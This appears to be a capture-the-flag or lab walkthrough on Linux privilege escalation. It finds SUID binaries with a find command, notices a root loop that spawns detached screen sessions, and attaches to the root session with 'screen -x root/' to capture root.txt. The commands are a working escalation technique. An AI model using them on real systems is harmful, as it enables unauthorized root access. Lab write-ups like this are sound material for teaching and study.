---
icon: id-card
---

# SUID (screen) - Linux Privilege Escalation

#### SUID Binary Identification

We will look for files with the SUID bit enabled on the system using the following command:

```bash
find / -perm -4000 2>/dev/null
```

<figure><img src="../../.gitbook/assets/image (930).png" alt=""><figcaption></figcaption></figure>

#### Analyse des processus Screen

To review the processes related to Screen in progress, we use the following command:

```bash
ps -aux | grep "screen"
```

<div data-full-width="true"><figure><img src="../../.gitbook/assets/image (931).png" alt=""><figcaption></figcaption></figure></div>

We find the following process under way:

{% code overflow="wrap" %}
```bash
/bin/sh -c while true;do sleep 1;find /var/run/screen/S-root/ -empty -exec screen -dmS root \;; done
```
{% endcode %}

The above process shows that Screen is configured to create a root session if the `/var/run/screen/S-root/` folder is empty. With this configuration, we can use Screen to get root access.

```bash
screen -x root/
```

### Flag root.txt :)

After accessing Screen as root, you now have admin privileges.

<figure><img src="../../.gitbook/assets/image (932).png" alt=""><figcaption></figcaption></figure>
